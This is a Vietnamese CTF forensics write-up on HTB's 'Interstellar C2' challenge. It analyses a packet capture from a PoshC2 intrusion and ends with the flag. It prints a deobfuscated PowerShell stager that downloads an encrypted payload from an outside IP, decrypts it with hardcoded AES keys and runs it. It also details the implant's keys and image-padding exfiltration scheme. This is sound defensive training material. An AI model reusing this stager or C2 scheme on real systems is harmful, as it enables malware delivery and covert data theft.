---
title: "Interstellar C2"
description: "We noticed some interesting traffic coming from outer space. An unknown group is using a Command and Control server. After an exhaustive investigation, we..."
pubDate: 2026-05-27
lang: vi
category: writeup
ctf: "HTB Forensics"
difficulty: "Medium"
tags:
  - "Writeup"
  - "Forensics"
  - "HTB"
  - "Medium"
cover: "/images/covers/htb.jpg"
---

### 1. Analysis
* **Given:** một file pcapng tên `capture.pcapng`
* **Description:** Chúng tôi phát hiện một số traffic thú vị đến từ ngoài không gian. Một nhóm không rõ danh tính đang sử dụng một Command and Control server. Sau quá trình điều tra kỹ lưỡng, chúng tôi phát hiện chúng đã lây nhiễm nhiều nhà khoa học tại phòng nghiên cứu riêng của Pandora. Các nghiên cứu quý giá đang gặp nguy hiểm. Bạn có thể tìm ra cách server hoạt động và lấy lại những gì đã bị đánh cắp không?
* **Hints:**   
    * Không có gợi ý

### 2. Investigation
Một bài C2 đi kèm file pcapng, chuẩn combo r, phân tích thôi.

Kiểm tra file qua `Protocol Hierarchy`, mình thấy gần như toàn bộ payload được truyền qua TCP nên chọn follow TCP stream.

Ở stream 0, có một script PowerShell bị obfuscate nhẹ:

![](/images/posts/interstellar-c2/pic1.png)

Dùng [PowerShell Deobfuscator](https://minusone.skyblue.team/), ta dễ dàng deobfuscate đoạn script:

```ps1
& "set-item" "vAriAble:qLz0so" ([Type]"SySTEM.io.FilEmode")
& "set-variable" l60Yu3 ([Type]"sYStem.SeCuRiTY.crypTOgRAphY.aeS")
& "set-variable" BI34 ([Type]"sySTEm.secURITY.CrYpTogrAPHY.CrypTOSTReAmmoDE")

${PTF} = "$env:temp\94974f08-5853-41ab-938a-ae1bd86d8e51"
& "import-module" "BitsTransfer"
& "start-bitstransfer" -Source "http://64.226.84.200/94974f08-5853-41ab-938a-ae1bd86d8e51" -Destination ${pTf}
${Fs} = & "new-object" "IO.FileStream" (${pTf}, (& "childitem" "VAriablE:QLz0sO").VALue::Op`en)
${MS} = & "new-object" "System.IO.MemoryStream"
${aes} = (& "gi" VARiaBLe:l60Yu3).VAluE::Create.Invoke()
${aEs}.Ke`y`size = 128
${KEY} = [Byte[]](0, 1, 1, 0, 0, 1, 1, 0, 0, 1, 1, 0, 1, 1, 0, 0)
${iv} = [Byte[]](0, 1, 1, 0, 0, 0, 0, 1, 0, 1, 1, 0, 0, 1, 1, 1)
${aES}.K`ey = ${KEY}
${Aes}.I`v = ${iV}
${cS} = & "new-object" "System.Security.Cryptography.CryptoStream" (${mS}, ${aEs}.Createdecryptor.Invoke(), (& "get-variable" bI34 -VaLue)::W`rite)
${fs}.Copyto.Invoke(${Cs})
${decD} = ${Ms}.Toarray.Invoke()
${CS}.Write.Invoke(${dECD}, 0, ${dECd}.Leng`th)
${DeCd} | & "set-content" -Path "$env:temp\tmp7102591.exe" -Encoding "Byte"
& "$env:temp\tmp7102591.exe"
```

Script này tải một file từ `http://64.226.84.200/94974f08-5853-41ab-938a-ae1bd86d8e51`, sau đó dùng AES-128 với key và IV được hardcode trong script để decrypt file, rồi lưu vào `%TEMP%\tmp7102591.exe` và thực thi.

Ở `TCP stream 2`, mình lấy được file đã bị mã hóa:

![](/images/posts/interstellar-c2/pic2.png)

Dùng CyberChef decrypt file này, mình thu được một malware khác, lần này là một file `.exe`:

![](/images/posts/interstellar-c2/pic3.png)

Upload file độc hại này lên `VirusTotal`, nó là dropper của `PoshC2` - [About PoshC2](https://github.com/nettitude/PoshC2):

![](/images/posts/interstellar-c2/pic4.png)

* **PoshC2:** là một Command and Control framework mã nguồn mở thường dùng cho hoạt động red team, post-exploitation và lateral movement. Nó hỗ trợ nhiều loại implant như PowerShell, C#, Python, Linux và macOS/JXA, nên rất linh hoạt trên nhiều môi trường mục tiêu.

Sau khi tìm hiểu, mình thấy bài viết này phân tích rất chi tiết về PoshC2, thậm chí chỉ cả cách decrypt traffic, bạn có thể đọc thêm tại đây [PoshC2](https://www.keysight.com/blogs/en/tech/nwvs/2021/08/28/posh-c2-command-and-control). Tuy nhiên mình vẫn phân tích file `.exe` từ đầu xem có custom config nào không (và sau vài bước thì thấy không có gì bị sửa đổi).

Đầu tiên, chạy `file payload.exe` thấy đây là .NET assembly, nên mình dùng dnSpy phân tích tiếp:

![](/images/posts/interstellar-c2/pic5.png)

Mình tìm hàm `Encryption`, bên trong trông như sau:

![](/images/posts/interstellar-c2/pic6.png)

Rõ ràng thuật toán mã hóa chính nằm trong `CreateCam`, nhận tham số là key và chuỗi đã decode base64. Ngoài ra hàm này cũng dùng `Gzip` để nén payload nếu tham số `comp` là true.

![](/images/posts/interstellar-c2/pic7.png)

Thuật toán mã hóa dùng trong `CreateCam` là **Rijndael** hoặc **AES** tùy thuộc vào biến bool `rij`, nhưng `Rijndael` được ưu tiên.

* **Rijndael** là mã hóa khối đối xứng, là thuật toán được NIST chọn để trở thành AES, nhưng trong `.NET` thì Rijndael và AES không hoàn toàn giống nhau.
* **AES** là phiên bản giới hạn hơn của Rijndael:
    - AES luôn dùng block size 128 bit.
    - AES hỗ trợ key size 128, 192 hoặc 256 bit.
    - Rijndael hỗ trợ block size linh hoạt hơn tùy theo cách triển khai.

Tiếp theo, trong hàm `primer()`, mình thấy chuỗi key mã hóa base64 `DGCzi057IDmHvgTVE2gm60w8quqfpMD+o8qCBGpYItc=` được hardcode trong code:

![](/images/posts/interstellar-c2/pic8.png)

Hàm `primer()` dùng key này làm staging key ban đầu để mã hóa gói check-in đầu tiên từ `/Kettie/Emmie/Anni?Theda=Merrilee?c` và giải mã response từ C2. Response sau khi decrypt chứa cấu hình implant thật, bao gồm `NEWKEY` - đây sẽ là key được `ImplantCore()` sử dụng về sau cho traffic nhận task và trả về output lệnh:

![](/images/posts/interstellar-c2/pic9.png)

Decrypt gói tin này bằng CyberChef, mình trích xuất được `NEWKEY` = `nUbFDDJadpsuGML4Jxsq58nILvjoNu76u4FIHVGIKSQ=`:

![](/images/posts/interstellar-c2/pic10.png)

Một class thú vị khác là `Exec()`: nó gọi `Encryption()` đồng thời có biến `cmdoutput` được chuyển từ chuỗi base64 rồi đưa qua hàm `GetImgData`:

![](/images/posts/interstellar-c2/pic18.png)

![](/images/posts/interstellar-c2/pic11.png)

`GetImgData` chèn thêm một lớp bọc 1500 byte vào trước output lệnh thật. Đầu tiên nó chọn ngẫu nhiên một blob dạng ảnh mã hóa Base64 từ `_newImgs`, decode nó, rồi lấp các byte còn lại cho tới offset 1500 bằng một chuỗi UTF-8 ngẫu nhiên. `cmdoutput` thực sự được nối ngay sau phần padding này.

Do đó, output lệnh thật bắt đầu từ offset `1500` (tính từ 0) trong các ảnh được gửi đi. Quay lại file `.pcapng` ban đầu, có rất nhiều POST request gửi tới C2 server giống hệt như dropper mô tả:

![](/images/posts/interstellar-c2/pic12.png)

Mình trích xuất các artifact (chính là các file ảnh) để decrypt `cmdoutput` bằng CyberChef. Trong số các ảnh PNG lấy được có một ảnh nặng hơn hẳn các ảnh còn lại nên mình decrypt nó trước:

![](/images/posts/interstellar-c2/pic13.png)

![](/images/posts/interstellar-c2/pic14.png)

Đó là một file gzip, mình lưu lại rồi dùng `gunzip` giải nén. Bên trong là một file chứa đầy chuỗi base64, decode ra thì được một file `.png`:

![](/images/posts/interstellar-c2/pic15.png)

![](/images/posts/interstellar-c2/pic16.png)

Mở ảnh ra là lấy được flag:

![](/images/posts/interstellar-c2/pic17.png)
    
### 3. Solution
1. **Kết quả:** Flag là `HTB{hOw_c4N_y0U_s3e_pOSH_cOmM4nd?}`
